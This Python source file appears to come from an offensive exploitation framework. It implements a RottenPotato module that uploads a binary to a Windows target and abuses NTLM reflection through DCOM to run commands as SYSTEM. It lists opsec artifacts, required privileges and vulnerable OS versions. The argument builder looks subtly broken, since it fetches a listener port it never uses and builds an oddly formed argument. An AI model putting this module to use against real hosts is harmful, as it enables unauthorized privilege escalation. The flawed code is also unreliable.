"""
winxploit.modules.escalation.potato.rotten_potato - RottenPotato
=================================================================

Implements the RottenPotato privilege escalation technique which abuses
NTLM reflection via the DCOM OXID resolver to impersonate SYSTEM.

**Mechanism**: The exploit triggers DCOM activation which results in an
NTLM authentication attempt to a controlled named pipe.  The captured
token is then impersonated to execute commands as SYSTEM.

This is a legacy technique that has been superseded by JuicyPotato and
newer variants.  It is included for completeness when targeting older
unpatched systems where JuicyPotato's CLSID requirement cannot be met.

Affected OS: Windows 10 (pre-1809), Windows Server 2016.

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token Impersonation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from winxploit.core.module_base import (
    OpsecRating,
    Reliability,
)
from winxploit.modules.escalation.potato.base import PotatoModuleBase


class RottenPotato(PotatoModuleBase):
    """RottenPotato privilege escalation via NTLM reflection through DCOM.

    This is one of the original Potato techniques.  It negotiates an NTLM
    authentication via DCOM and reflects it to impersonate the SYSTEM token.
    Superseded by JuicyPotato which provides CLSID selection for broader
    compatibility.
    """

    # -- Module metadata ---------------------------------------------------

    name = "escalation/potato/rotten_potato"
    description = (
        "RottenPotato -- NTLM reflection via DCOM OXID for SYSTEM "
        "token impersonation on legacy Windows"
    )
    authors = ["@FoxgloveSec", "@breenmachine", "Hackchive Labs"]
    references = [
        "https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/",
        "https://github.com/foxglovesec/RottenPotato",
        "https://attack.mitre.org/techniques/T1134/001/",
    ]
    mitre_attack = ["T1134.001"]
    required_privileges = ["SeImpersonatePrivilege"]
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Binary upload to target filesystem",
        "Process creation (rottenpotato executable)",
        "DCOM activation and NTLM negotiation",
    ]
    reliability = Reliability.DEPRECATED
    affected_os = [
        "Windows 10 (pre-1809)",
        "Windows Server 2016",
    ]

    variant_name = "rotten_potato"
    variant_binary = "rottenpotato.exe"

    # -- Command args ------------------------------------------------------

    def _build_command_args(self) -> str:
        """Build RottenPotato command-line arguments.

        RottenPotato has a simpler interface -- it primarily takes the
        command to execute and a listener port.
        """
        command = self.get_option("COMMAND")
        self.get_option("LISTENER_PORT")

        args = [
            f't "{command}"',
        ]

        return " ".join(args)
